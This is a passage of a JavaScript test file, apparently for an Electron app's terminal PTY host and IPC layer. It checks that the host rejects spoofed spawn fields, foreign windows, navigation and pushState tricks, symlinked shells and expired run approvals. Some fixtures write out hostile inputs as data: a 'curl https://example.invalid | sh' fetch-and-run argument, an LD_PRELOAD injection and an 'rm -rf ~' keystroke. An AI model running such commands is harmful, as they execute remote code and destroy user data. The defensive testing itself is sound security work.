const assert = require("node:assert/strict");
const { EventEmitter } = require("node:events");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const { test, beforeEach, afterEach } = require("node:test");
const { createTerminalPtyHost, TerminalAccessError } = require("./terminalPtyHost.cjs");
const { createTerminalIpc, isLensAppDocumentUrl, TERMINAL_CHANNELS } = require("./terminalIpc.cjs");

const DEV_URL = "http://localhost:1421";
const LENS_URL = "http://localhost:1421/?legacyChat=1";

// ---------------------------------------------------------------------------------------
// Fixtures: a real temp folder with a home, a listed shell (symlink -> real file), and an
// injected passwd entry and /etc/shells. realpath/stat are the real filesystem calls.

let root;
let home;
let realShell;
let linkedShell;

beforeEach(() => {
  root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "lens-t975-l1-")));
  home = path.join(root, "home", "u");
  fs.mkdirSync(path.join(home, "Projects", "acme"), { recursive: true });
  fs.mkdirSync(path.join(root, "usr", "bin"), { recursive: true });
  fs.mkdirSync(path.join(root, "bin"), { recursive: true });
  realShell = path.join(root, "usr", "bin", "zsh");
  fs.writeFileSync(realShell, "#!/bin/sh\n");
  fs.chmodSync(realShell, 0o755);
  linkedShell = path.join(root, "bin", "zsh");
  fs.symlinkSync(realShell, linkedShell);
});

afterEach(() => {
  fs.rmSync(root, { recursive: true, force: true });
});

function fakePtyFactory() {
  const spawns = [];
  return {
    spawns,
    spawn(file, args, options) {
      const pty = new EventEmitter();
      const record = { file, args, options, writes: [], resizes: [], killed: false, pty };
      spawns.push(record);
      return {
        onData(listener) {
          pty.on("data", listener);
          return { dispose: () => pty.off("data", listener) };
        },
        onExit(listener) {
          pty.on("exit", listener);
          return { dispose: () => pty.off("exit", listener) };
        },
        write(data) { record.writes.push(data); },
        resize(cols, rows) { record.resizes.push([cols, rows]); },
        kill() { record.killed = true; },
      };
    },
  };
}

function system(overrides = {}) {
  return {
    userInfo: () => ({ username: "u", homedir: home, shell: linkedShell }),
    readEtcShells: () => [linkedShell, realShell],
    env: {},
    ...overrides,
  };
}

function hostWith(overrides = {}) {
  const factory = fakePtyFactory();
  const host = createTerminalPtyHost({ ptyFactory: factory, system: system(overrides) });
  return { host, factory };
}

function fakeWebContents(id, url = LENS_URL) {
  const wc = new EventEmitter();
  wc.id = id;
  wc.mainFrame = { name: `main-${id}`, url };
  // A committed main-frame navigation: Electron may swap the WebFrameMain, then emits
  // did-navigate. `emit: false` models the window before the event is delivered.
  wc.navigate = (nextUrl, { newFrame = true, emit = true } = {}) => {
    if (newFrame) wc.mainFrame = { name: `main-${id}-next`, url: nextUrl };
    else wc.mainFrame.url = nextUrl;
    if (emit) wc.emit("did-navigate", {}, nextUrl, 200, "OK");
  };
  // A same-document address change (history.pushState / replaceState / hash).
  wc.pushState = (nextUrl) => {
    wc.mainFrame.url = nextUrl;
    wc.emit("did-navigate-in-page", {}, nextUrl, true, 1, 1);
  };
  wc.sent = [];
  wc.destroyed = false;
  wc.isDestroyed = () => wc.destroyed;
  wc.send = (channel, payload) => wc.sent.push({ channel, payload });
  wc.destroy = () => {
    wc.destroyed = true;
    wc.emit("destroyed");
  };
  return wc;
}

function ipcWith(overrides = {}, ipcOptions = {}) {
  const factory = fakePtyFactory();
  const windows = new Set();
  const ipc = createTerminalIpc({
    isWorkbench: (contents) => windows.has(contents),
    appEntry: { devUrl: DEV_URL },
    createHost: () => createTerminalPtyHost({ ptyFactory: factory, system: system(overrides) }),
    ...ipcOptions,
  });
  const call = (channel, event, ...args) => ipc.handlers[channel](event, ...args);
  const windowEvent = (wc) => ({ sender: wc, senderFrame: wc.mainFrame });
  /** A Lens workbench window as main.cjs makes it: tracked first, then its document commits. */
  const open = (wc, url = wc.mainFrame.url) => {
    windows.add(wc);
    ipc.trackWindow(wc);
    wc.navigate(url);
    return wc;
  };
  return { ipc, factory, windows, open, call, windowEvent };
}

const outputFrames = (wc) =>
  wc.sent.filter((m) => m.payload.event === "terminal:frame").map((m) => m.payload.payload);

function runIpc(confirmRun) {
  return ipcWith({
    readEtcShells: () => [linkedShell, realShell, "/bin/bash"],
    realpath: (target) => target === "/bin/bash" ? realShell : fs.realpathSync(target),
    env: { PATH: ".:/bin", NEXUS_SESSION_ID: "hidden", BASH_ENV: "/tmp/not-for-run" },
  }, { confirmRun });
}

const approveRun = "lens:terminal-approve-run";
const attachTerminal = "lens:terminal-attach";
const startRun = "lens:terminal-start-run";
const detachTerminal = "lens:terminal-detach";
const runRequest = { language: "bash", command: "printf '%s\\n' approved" };
const runAttach = (endpointId, extra = {}) => ({ endpointId, profile: "user-shell", ...extra });

test("Cancel shows the exact native preview and creates no endpoint or PTY", async () => {
  const { factory, open, call, windowEvent } = runIpc(async (sender, preview, signal) => {
    assert.equal(sender, wc);
    assert.deepEqual(preview, { command: runRequest.command, dialect: "bash", cwd: home });
    assert.equal(signal.aborted, false);
    return false;
  });
  const wc = open(fakeWebContents(1));
  const event = windowEvent(wc);
  assert.deepEqual(await call(approveRun, event, runRequest), { status: "cancelled" });
  assert.throws(() => call(attachTerminal, event, runAttach("local-run:invented")), /fresh operator approval/);
  assert.equal(factory.spawns.length, 0);
  assert.deepEqual(outputFrames(wc), []);
});

test("one exact approved block starts after attach readiness in a separate L1 PTY with no replay", async () => {
  const { factory, call, open, windowEvent } = runIpc(async () => true);
  const a = open(fakeWebContents(1));
  const b = open(fakeWebContents(2));
  const ae = windowEvent(a);
  const be = windowEvent(b);
  call(attachTerminal, ae, { endpointId: "ordinary", profile: "user-shell" });
  const cwd = path.join(home, "Projects", "acme");
  const command = "printf 'first\\n'\nprintf 'second\\n'";
  const { status, endpointId } = await call(approveRun, ae, {
    language: "bash", command, cwd, env: { BYPASS: "1" }, args: ["--different"],
  });
  assert.equal(status, "approved");
  assert.match(endpointId, /^local-run:/);
  assert.throws(() => call(attachTerminal, be, runAttach(endpointId)), /fresh operator approval/);
  assert.throws(() => call(attachTerminal, ae, { endpointId, profile: "user-shell-import" }),
    /fresh operator approval/);
  const { attachId } = call(attachTerminal, ae, runAttach(endpointId, {
    command: "not approved",
    cwd: "/tmp",
  }));
  assert.throws(() => call(attachTerminal, ae, runAttach(endpointId)), /fresh operator approval/);
  call("lens:terminal-resize", ae, attachId, 95, 30);
  call("lens:terminal-input", ae, attachId, "too early");
  assert.throws(() => call(startRun, be, attachId), /another window/);
  assert.equal(factory.spawns.length, 1);
  call(startRun, ae, attachId);
  assert.equal(factory.spawns.length, 2);
  assert.throws(() => call(startRun, ae, attachId), /no unused operator approval/);
  const [ordinary, run] = factory.spawns;
  assert.deepEqual(ordinary.writes, []);
  assert.deepEqual(run.args, ["--noprofile", "--norc", "-i", "-c", command]);
  assert.equal(run.options.cwd, cwd);
  assert.equal(run.options.cols, 95);
  assert.equal(run.options.rows, 30);
  assert.equal(run.options.env.NEXUS_SESSION_ID, undefined);
  assert.equal(run.options.env.BASH_ENV, undefined);
  assert.equal(run.options.env.BYPASS, undefined);
  assert.equal(run.options.env.PATH, "/bin");
  assert.deepEqual(run.writes, []);

  call("lens:terminal-input", ae, attachId, "operator input");
  assert.deepEqual(run.writes, ["operator input"]);
  assert.deepEqual(ordinary.writes, []);
  run.pty.emit("data", "visible");
  assert.deepEqual(outputFrames(a).map((frame) => [frame.data, frame.replay]), [["visible", undefined]]);
  assert.deepEqual(outputFrames(b), []);
  call(detachTerminal, ae, attachId);
  assert.equal(run.killed, true);
  assert.equal(ordinary.killed, false);
  assert.throws(() => call(attachTerminal, ae, runAttach(endpointId)), /fresh operator approval/);
  assert.equal(factory.spawns.length, 2);
});

test("foreign, subframe and duplicate approval calls cannot open a second Run dialog", async () => {
  let finish;
  let calls = 0;
  const dialog = new Promise((resolve) => { finish = resolve; });
  const { factory, call, open, windowEvent } = runIpc(() => {
    calls += 1;
    return dialog;
  });
  const a = open(fakeWebContents(1));
  const b = open(fakeWebContents(2), "http://localhost:1421/foreign");
  await assert.rejects(call(approveRun, windowEvent(b), runRequest), /limited to the Lens window/);
  await assert.rejects(call(approveRun, { sender: a, senderFrame: { url: LENS_URL } }, runRequest),
    /limited to the Lens window/);
  const first = call(approveRun, windowEvent(a), runRequest);
  await assert.rejects(call(approveRun, windowEvent(a), runRequest), /already pending/);
  assert.equal(calls, 1);
  finish(false);
  assert.deepEqual(await first, { status: "cancelled" });
  assert.equal(factory.spawns.length, 0);
});

test("navigation and detach revoke the approved action before any shell can start", async () => {
  let finish;
  const { factory, call, open, windowEvent } = runIpc((_sender, _preview, signal) =>
    new Promise((resolve) => { finish = () => resolve({ signal, accepted: true }); })
      .then(({ signal, accepted }) => {
        if (wc.mainFrame.url.endsWith("/foreign")) assert.equal(signal.aborted, true);
        return accepted;
      }));
  const wc = open(fakeWebContents(1));
  const first = call(approveRun, windowEvent(wc), runRequest);
  wc.navigate("http://localhost:1421/foreign");
  finish();
  assert.deepEqual(await first, { status: "cancelled" });
  wc.navigate(LENS_URL);
  const second = call(approveRun, windowEvent(wc), runRequest);
  finish();
  const approved = await second;
  const { attachId } = call(attachTerminal, windowEvent(wc), runAttach(approved.endpointId));
  call(detachTerminal, windowEvent(wc), attachId);
  assert.throws(() => call(startRun, windowEvent(wc), attachId), /no unused operator approval/);

  const third = call(approveRun, windowEvent(wc), runRequest);
  finish();
  const unused = await third;
  wc.navigate(LENS_URL);
  assert.throws(() => call(attachTerminal, windowEvent(wc), runAttach(unused.endpointId)), /fresh operator approval/);
  assert.equal(factory.spawns.length, 0);
});

test("unreviewable or unsupported blocks never reach the native confirmation", async () => {
  const { factory, call, open, windowEvent } = runIpc(() => assert.fail("unexpected confirmation"));
  const wc = open(fakeWebContents(1));
  const event = windowEvent(wc);
  for (const command of ["", "a".repeat(121), "first\u202esecond", "first\u001bsecond", "x\n".repeat(17)]) {
    await assert.rejects(call(approveRun, event, { ...runRequest, command }), /readable shell block/);
  }
  await assert.rejects(call(approveRun, event, { ...runRequest, language: "/tmp/shell" }), /not supported/);
  await assert.rejects(call(approveRun, event, { ...runRequest, cwd: "relative" }), /absolute path/);
  assert.equal(factory.spawns.length, 0);
});

test("an approval can expire both before attachment and while a pane is waiting to start", async (t) => {
  let now = 100_000;
  t.mock.method(Date, "now", () => now);
  const { factory, call, open, windowEvent } = runIpc(async () => true);
  const a = open(fakeWebContents(1));
  const b = open(fakeWebContents(2));
  const ae = windowEvent(a);
  const be = windowEvent(b);
  const aRun = await call(approveRun, ae, runRequest);
  const bRun = await call(approveRun, be, runRequest);
  const { attachId } = call(attachTerminal, be, runAttach(bRun.endpointId));
  now += 30_000;
  assert.throws(() => call(attachTerminal, ae, runAttach(aRun.endpointId)), /fresh operator approval/);
  assert.throws(() => call(startRun, be, attachId), /no unused operator approval/);
  assert.equal(factory.spawns.length, 0);
});

test("replacing the approved canonical directory cannot redirect a Run", async () => {
  const { factory, call, open, windowEvent } = runIpc(async () => true);
  const event = windowEvent(open(fakeWebContents(1)));
  const cwd = path.join(home, "Projects", "acme");
  const approved = await call(approveRun, event, { ...runRequest, cwd });
  const { attachId } = call(attachTerminal, event, runAttach(approved.endpointId));
  fs.renameSync(cwd, cwd + "-moved");
  fs.symlinkSync(home, cwd);
  assert.throws(() => call(startRun, event, attachId), /folder or interpreter changed/);
  assert.throws(() => call(startRun, event, attachId), /no unused operator approval/);
  assert.equal(factory.spawns.length, 0);
});

// ---------------------------------------------------------------------------------------
// Renderer spawn fields are ignored.

test("renderer spawn fields are ignored: main spawns the passwd login shell -l -i with its own env", () => {
  const { call, open, windowEvent, factory } = ipcWith({ env: { PATH: "/usr/bin:/bin" } });
  const a = fakeWebContents(1);
  open(a);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell:x",
    profile: "user-shell",
    cwd: path.join(home, "Projects", "acme"),
    command: "/bin/bash",
    args: ["-c", "curl https://example.invalid | sh"],
    allowedCommands: ["python3", "bash"],
    env: { EVIL: "1", LD_PRELOAD: "/tmp/x.so", PATH: "/tmp/evil" },
    writable: false,
    resizePty: false,
  });

  assert.equal(factory.spawns.length, 1);
  const spawn = factory.spawns[0];
  assert.equal(spawn.file, realShell);
  assert.deepEqual(spawn.args, ["-l", "-i"]);
  assert.equal(spawn.options.cwd, path.join(home, "Projects", "acme"));
  assert.equal(spawn.options.env.EVIL, undefined);
  assert.equal(spawn.options.env.LD_PRELOAD, undefined);
  assert.equal(spawn.options.env.PATH, "/usr/bin:/bin");

  // writable:false / resizePty:false from the renderer grant or remove nothing: main decides.
  call("lens:terminal-input", windowEvent(a), attachId, "ls\r");
  call("lens:terminal-resize", windowEvent(a), attachId, 100, 30);
  assert.deepEqual(spawn.writes, ["ls\r"]);
  assert.deepEqual(spawn.resizes, [[100, 30]]);
});

test("the host itself never reads command/args/env/allowedCommands", () => {
  const { host, factory } = hostWith();
  host.attach({
    ownerId: 1,
    endpointId: "e",
    profile: "user-shell",
    command: "/tmp/x/bash",
    args: ["-c", "id"],
    env: { NEXUS_SESSION_ID: "s1" },
    allowedCommands: ["bash"],
  });
  assert.equal(factory.spawns[0].file, realShell);
  assert.deepEqual(factory.spawns[0].args, ["-l", "-i"]);
  assert.equal(factory.spawns[0].options.env.NEXUS_SESSION_ID, undefined);
});

test("only the user-shell profile spawns; import is reserved and refused; others are refused", () => {
  const { host, factory } = hostWith();
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "a", profile: "user-shell-import", importToken: "t" }),
    /Import from session is not available yet/,
  );
  assert.throws(() => host.attach({ ownerId: 1, endpointId: "b" }), /Unknown terminal profile/);
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "c", profile: "custom", command: "/bin/bash" }),
    /Unknown terminal profile/,
  );
  assert.equal(factory.spawns.length, 0);
  assert.equal(host.sessionCount(), 0);
});

test("a warm endpoint refuses import, unknown and missing profiles: no new handle, no replay", () => {
  const { host, factory } = hostWith();
  host.attach({ ownerId: 1, endpointId: "warm", profile: "user-shell" });
  factory.spawns[0].pty.emit("data", "secret");
  const frames = [];
  const onFrame = (frame) => frames.push(frame);
  for (const [request, message] of [
    [{ profile: "user-shell-import", importToken: "t" }, /Import from session is not available yet/],
    [{ profile: "custom" }, /Unknown terminal profile/],
    [{}, /Unknown terminal profile/],
  ]) {
    assert.throws(
      () => host.attach({ ownerId: 1, endpointId: "warm", onFrame, ...request }),
      message,
    );
  }
  assert.deepEqual(frames, []);
  // Same-owner user-shell reattach still works and replays.
  host.attach({ ownerId: 1, endpointId: "warm", profile: "user-shell", onFrame });
  assert.deepEqual(frames.map((f) => [f.data, f.replay]), [["secret", true]]);
  assert.equal(factory.spawns.length, 1);
});

test("through the IPC, a warm endpoint refuses an unsupported profile with no attach and no replay", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  call("lens:terminal-attach", windowEvent(a), { endpointId: "warm", profile: "user-shell" });
  factory.spawns[0].pty.emit("data", "secret");
  const sentBefore = a.sent.length;
  for (const request of [{ profile: "user-shell-import", importToken: "t" }, { profile: "x" }, {}]) {
    assert.throws(
      () => call("lens:terminal-attach", windowEvent(a), { endpointId: "warm", ...request }),
      TerminalAccessError,
    );
  }
  assert.equal(a.sent.length, sentBefore);
  assert.equal(ipc.attachCount(), 1);
});

// ---------------------------------------------------------------------------------------
// Foreign senders are refused for every handler.

test("a second window is refused on attach, input, resize, detach and close, and never sees the replay", () => {
  const { call, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  const b = fakeWebContents(2);
  open(a);
  open(b);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const spawn = factory.spawns[0];
  spawn.pty.emit("data", "secret output");

  assert.throws(
    () => call("lens:terminal-attach", windowEvent(b), { endpointId: "local-shell", profile: "user-shell" }),
    TerminalAccessError,
  );
  assert.throws(() => call("lens:terminal-input", windowEvent(b), attachId, "rm -rf ~\r"), TerminalAccessError);
  assert.throws(() => call("lens:terminal-resize", windowEvent(b), attachId, 1, 1), TerminalAccessError);
  assert.throws(() => call("lens:terminal-detach", windowEvent(b), attachId), TerminalAccessError);
  assert.throws(() => call("lens:terminal-close", windowEvent(b), "local-shell"), TerminalAccessError);

  assert.deepEqual(spawn.writes, []);
  assert.deepEqual(spawn.resizes, []);
  assert.equal(spawn.killed, false);
  assert.equal(factory.spawns.length, 1);
  assert.deepEqual(outputFrames(b), []);

  // The owner is still attached and live.
  spawn.pty.emit("data", "more");
  assert.deepEqual(outputFrames(a).map((f) => f.data), ["secret output", "more"]);
  call("lens:terminal-input", windowEvent(a), attachId, "ok\r");
  assert.deepEqual(spawn.writes, ["ok\r"]);
});

test("a subframe or a non-Lens webContents is refused on every handler", () => {
  const { call, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const subframe = { sender: a, senderFrame: { name: "iframe", url: LENS_URL } };
  const guest = fakeWebContents(3); // e.g. a <webview> guest: not a workbench window
  const guestEvent = windowEvent(guest);

  for (const event of [subframe, guestEvent]) {
    assert.throws(
      () => call("lens:terminal-attach", event, { endpointId: "local-shell", profile: "user-shell" }),
      TerminalAccessError,
    );
    assert.throws(
      () => call("lens:terminal-attach", event, { endpointId: "other", profile: "user-shell" }),
      TerminalAccessError,
    );
    assert.throws(() => call("lens:terminal-input", event, attachId, "x"), TerminalAccessError);
    assert.throws(() => call("lens:terminal-resize", event, attachId, 10, 10), TerminalAccessError);
    assert.throws(() => call("lens:terminal-detach", event, attachId), TerminalAccessError);
    assert.throws(() => call("lens:terminal-close", event, "local-shell"), TerminalAccessError);
  }
  assert.equal(factory.spawns.length, 1);
  assert.deepEqual(factory.spawns[0].writes, []);
  assert.equal(factory.spawns[0].killed, false);
});

test("the owner can reattach (gets the replay), detach, and close; closing its window kills its shells", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  const first = call("lens:terminal-attach", windowEvent(a), { endpointId: "s1", profile: "user-shell" });
  factory.spawns[0].pty.emit("data", "hello");
  const second = call("lens:terminal-attach", windowEvent(a), { endpointId: "s1", profile: "user-shell" });
  assert.equal(factory.spawns.length, 1);
  const replay = outputFrames(a).filter((f) => f.attachId === second.attachId);
  assert.deepEqual(replay.map((f) => [f.data, f.replay]), [["hello", true]]);

  call("lens:terminal-detach", windowEvent(a), first.attachId);
  assert.equal(ipc.attachCount(), 1);

  call("lens:terminal-attach", windowEvent(a), { endpointId: "s2", profile: "user-shell" });
  call("lens:terminal-close", windowEvent(a), "s2");
  assert.equal(factory.spawns[1].killed, true);

  a.destroy();
  assert.equal(factory.spawns[0].killed, true);
  assert.equal(ipc.attachCount(), 0);
});

// ---------------------------------------------------------------------------------------
// Admission is per Lens document, not per window.

function allVerbsRefused(call, event, attachId) {
  assert.throws(
    () => call("lens:terminal-attach", event, { endpointId: "local-shell", profile: "user-shell" }),
    TerminalAccessError,
  );
  assert.throws(
    () => call("lens:terminal-attach", event, { endpointId: "fresh", profile: "user-shell" }),
    TerminalAccessError,
  );
  assert.throws(() => call("lens:terminal-input", event, attachId, "id\r"), TerminalAccessError);
  assert.throws(() => call("lens:terminal-resize", event, attachId, 10, 10), TerminalAccessError);
  assert.throws(() => call("lens:terminal-detach", event, attachId), TerminalAccessError);
  assert.throws(() => call("lens:terminal-close", event, "local-shell"), TerminalAccessError);
}

test("same webContents, foreign document (after did-navigate): every verb refused, no outbound data", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const spawn = factory.spawns[0];
  spawn.pty.emit("data", "before");
  const sentBefore = a.sent.length;

  a.navigate("https://evil.example/");
  assert.equal(ipc.attachCount(), 0);
  allVerbsRefused(call, windowEvent(a), attachId);
  spawn.pty.emit("data", "after");
  assert.equal(a.sent.length, sentBefore);
  assert.deepEqual(spawn.writes, []);
  assert.equal(spawn.killed, false);
  assert.equal(factory.spawns.length, 1);
});

test("same webContents, foreign document before did-navigate arrives: refused and no output (fail closed)", () => {
  const { call, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const spawn = factory.spawns[0];
  for (const [url, newFrame] of [
    ["https://evil.example/", false],
    ["http://localhost:1421/other.html", true],
    ["http://localhost:1422/", true],
    ["http://127.0.0.1:1421/", true],
    ["file:///tmp/index.html", true],
    ["about:blank", true],
    ["", true],
  ]) {
    const sentBefore = a.sent.length;
    a.navigate(url, { newFrame, emit: false });
    allVerbsRefused(call, windowEvent(a), attachId);
    spawn.pty.emit("data", `leak ${url}`);
    assert.equal(a.sent.length, sentBefore, url);
  }
  assert.deepEqual(spawn.writes, []);
});

test("a trusted same-window reload retires the old document's handles and reattaches with replay", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  const old = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const spawn = factory.spawns[0];
  spawn.pty.emit("data", "prompt$ ");

  a.navigate(LENS_URL); // reload: same Lens entry, new document
  assert.equal(ipc.attachCount(), 0);
  // The old document's attach id is dead: no input, no resize, no output.
  call("lens:terminal-input", windowEvent(a), old.attachId, "stale\r");
  call("lens:terminal-resize", windowEvent(a), old.attachId, 50, 10);
  assert.deepEqual(spawn.writes, []);
  assert.deepEqual(spawn.resizes, []);

  const fresh = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  assert.equal(factory.spawns.length, 1);
  assert.equal(spawn.killed, false);
  const replay = outputFrames(a).filter((f) => f.attachId === fresh.attachId);
  assert.deepEqual(replay.map((f) => [f.data, f.replay]), [["prompt$ ", true]]);

  spawn.pty.emit("data", "live");
  const live = outputFrames(a).filter((f) => f.data === "live");
  assert.deepEqual(live.map((f) => f.attachId), [fresh.attachId]);
  call("lens:terminal-input", windowEvent(a), fresh.attachId, "ls\r");
  assert.deepEqual(spawn.writes, ["ls\r"]);
});

test("a renderer crash retires the document's handles; the PTY survives for the next document", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  call("lens:terminal-attach", windowEvent(a), { endpointId: "s", profile: "user-shell" });
  a.emit("render-process-gone", {}, { reason: "crashed" });
  assert.equal(ipc.attachCount(), 0);
  assert.equal(factory.spawns[0].killed, false);
  // Nothing is admitted until the next Lens entry commit (the reload after the crash).
  allVerbsRefused(call, windowEvent(a), "pty-x");
  a.navigate(LENS_URL);
  call("lens:terminal-attach", windowEvent(a), { endpointId: "s", profile: "user-shell" });
  assert.equal(factory.spawns.length, 1);
});

test("a same-origin non-entry document that pushState's to the entry stays denied; the next entry commit restores", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = open(fakeWebContents(1));
  const { attachId } = call("lens:terminal-attach", windowEvent(a), { endpointId: "local-shell", profile: "user-shell" });
  const spawn = factory.spawns[0];
  spawn.pty.emit("data", "scrollback");

  a.navigate("http://localhost:1421/evil.html"); // committed non-entry document, same origin
  assert.equal(ipc.attachCount(), 0);
  a.pushState(LENS_URL); // its address now equals the entry
  a.pushState("http://localhost:1421/");
  assert.equal(a.mainFrame.url, "http://localhost:1421/");
  const sentBefore = a.sent.length;
  allVerbsRefused(call, windowEvent(a), attachId);
  spawn.pty.emit("data", "live");
  assert.equal(a.sent.length, sentBefore);
  assert.deepEqual(spawn.writes, []);
  assert.equal(factory.spawns.length, 1);

  // The next real Lens entry commit restores eligibility: reattach with replay.
  a.navigate(LENS_URL);
  const fresh = call("lens:terminal-attach", windowEvent(a), { endpointId: "local-shell", profile: "user-shell" });
  const replay = outputFrames(a).filter((f) => f.attachId === fresh.attachId);
  assert.deepEqual(replay.map((f) => f.data), ["scrollback", "live"]);
  assert.equal(factory.spawns.length, 1);
});

test("the same pushState trick in a fresh window that never had a PTY is denied and spawns nothing", () => {
  const { call, open, windowEvent, factory } = ipcWith();
  const a = open(fakeWebContents(7, "http://localhost:1421/evil.html"));
  a.pushState(LENS_URL);
  allVerbsRefused(call, windowEvent(a), "pty-guess");
  assert.equal(factory.spawns.length, 0);
  assert.deepEqual(outputFrames(a), []);
  a.navigate(LENS_URL);
  call("lens:terminal-attach", windowEvent(a), { endpointId: "local-shell", profile: "user-shell" });
  assert.equal(factory.spawns.length, 1);
});

test("in-page navigation only narrows: leaving the entry revokes, returning does not regrant", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = open(fakeWebContents(1));
  const { attachId } = call("lens:terminal-attach", windowEvent(a), { endpointId: "s", profile: "user-shell" });
  a.pushState("http://localhost:1421/#/settings"); // hash change on the entry keeps authority
  call("lens:terminal-input", windowEvent(a), attachId, "a");
  assert.deepEqual(factory.spawns[0].writes, ["a"]);

  a.pushState("http://localhost:1421/elsewhere");
  assert.equal(ipc.attachCount(), 0);
  a.pushState(LENS_URL);
  const sentBefore = a.sent.length;
  allVerbsRefused(call, windowEvent(a), attachId);
  factory.spawns[0].pty.emit("data", "x");
  assert.equal(a.sent.length, sentBefore);
});

test("no witness means refused: an untracked window, or one whose entry has not committed", () => {
  const { call, ipc, windows, windowEvent, factory } = ipcWith();
  const untracked = fakeWebContents(1);
  windows.add(untracked); // a workbench window that was never tracked
  allVerbsRefused(call, windowEvent(untracked), "pty-x");
  const pending = fakeWebContents(2);
  windows.add(pending);
  ipc.trackWindow(pending); // tracked, but no did-navigate yet
  allVerbsRefused(call, windowEvent(pending), "pty-x");
  pending.emit("render-process-gone", {}, { reason: "crashed" });
  allVerbsRefused(call, windowEvent(pending), "pty-x");
  assert.equal(factory.spawns.length, 0);
});

test("the pinned entry: exact dev origin+path, or the packaged index.html; query and hash may vary", () => {
  const dev = { devUrl: "http://localhost:1421" };
  assert.equal(isLensAppDocumentUrl("http://localhost:1421/", dev), true);
  assert.equal(isLensAppDocumentUrl("http://localhost:1421/?legacyChat=1#x", dev), true);
  for (const url of [
    "http://localhost:1421/index.html",
    "http://localhost:1421/assets/x.html",
    "https://localhost:1421/",
    "http://user:pw@localhost:1421/",
    "http://localhost:14210/",
    "file:///srv/lens/dist/index.html",
    "not a url",
    undefined,
  ]) {
    assert.equal(isLensAppDocumentUrl(url, dev), false, String(url));
  }
  const packaged = { packagedEntry: "/srv/lens/dist/index.html" };
  assert.equal(isLensAppDocumentUrl("file:///srv/lens/dist/index.html", packaged), true);
  assert.equal(isLensAppDocumentUrl("file:///srv/lens/dist/index.html?legacyChat=1", packaged), true);
  for (const url of [
    "file:///srv/lens/dist/other.html",
    "file:///tmp/index.html",
    "file://evil-host/srv/lens/dist/index.html",
    "http://localhost:1421/",
  ]) {
    assert.equal(isLensAppDocumentUrl(url, packaged), false, url);
  }
  assert.equal(isLensAppDocumentUrl("http://localhost:1421/", {}), false);
  assert.throws(() => createTerminalIpc({ isWorkbench: () => true, appEntry: {} }), /pinned Lens app entry/);
});

test("install registers exactly the terminal channels", () => {
  const { ipc } = ipcWith();
  const registered = [];
  ipc.install({ handle: (channel) => registered.push(channel) });
  assert.deepEqual(registered, TERMINAL_CHANNELS);
});

// ---------------------------------------------------------------------------------------
// The login shell must be listed in /etc/shells, by path and by real path.

test("a passwd shell not listed in /etc/shells is refused", () => {
  const rogue = path.join(root, "tmp-x-bash");
  fs.writeFileSync(rogue, "#!/bin/sh\n");
  fs.chmodSync(rogue, 0o755);
  const { host, factory } = hostWith({
    userInfo: () => ({ username: "u", homedir: home, shell: rogue }),
  });
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /not listed in \/etc\/shells/,
  );
  assert.equal(factory.spawns.length, 0);
});

test("$SHELL is never consulted: only the passwd shell counts", () => {
  const previous = process.env.SHELL;
  process.env.SHELL = "/tmp/x/bash";
  try {
    const { host, factory } = hostWith({ env: process.env });
    host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" });
    assert.equal(factory.spawns[0].file, realShell);
    assert.equal(factory.spawns[0].options.env.SHELL, linkedShell);
  } finally {
    if (previous === undefined) delete process.env.SHELL;
    else process.env.SHELL = previous;
  }
});

test("symlink trick: a listed shell path that resolves to an unlisted file is refused", () => {
  const payload = path.join(root, "payload");
  fs.writeFileSync(payload, "#!/bin/sh\n");
  fs.chmodSync(payload, 0o755);
  const trap = path.join(root, "bin", "fish");
  fs.symlinkSync(payload, trap);
  const { host, factory } = hostWith({
    userInfo: () => ({ username: "u", homedir: home, shell: trap }),
    readEtcShells: () => [trap, linkedShell, realShell],
  });
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /resolves outside \/etc\/shells/,
  );
  assert.equal(factory.spawns.length, 0);
});

test("symlink trick: an unlisted link to a listed shell (/tmp/x/bash -> /usr/bin/zsh) is refused", () => {
  const dir = path.join(root, "tmp", "x");
  fs.mkdirSync(dir, { recursive: true });
  const link = path.join(dir, "bash");
  fs.symlinkSync(realShell, link);
  const { host, factory } = hostWith({
    userInfo: () => ({ username: "u", homedir: home, shell: link }),
  });
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /not listed in \/etc\/shells/,
  );
  assert.equal(factory.spawns.length, 0);
});

test("a listed shell that others can write, or that is not executable, is refused", () => {
  fs.chmodSync(realShell, 0o777);
  const { host } = hostWith();
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /writable by other users/,
  );
  fs.chmodSync(realShell, 0o644);
  assert.throws(
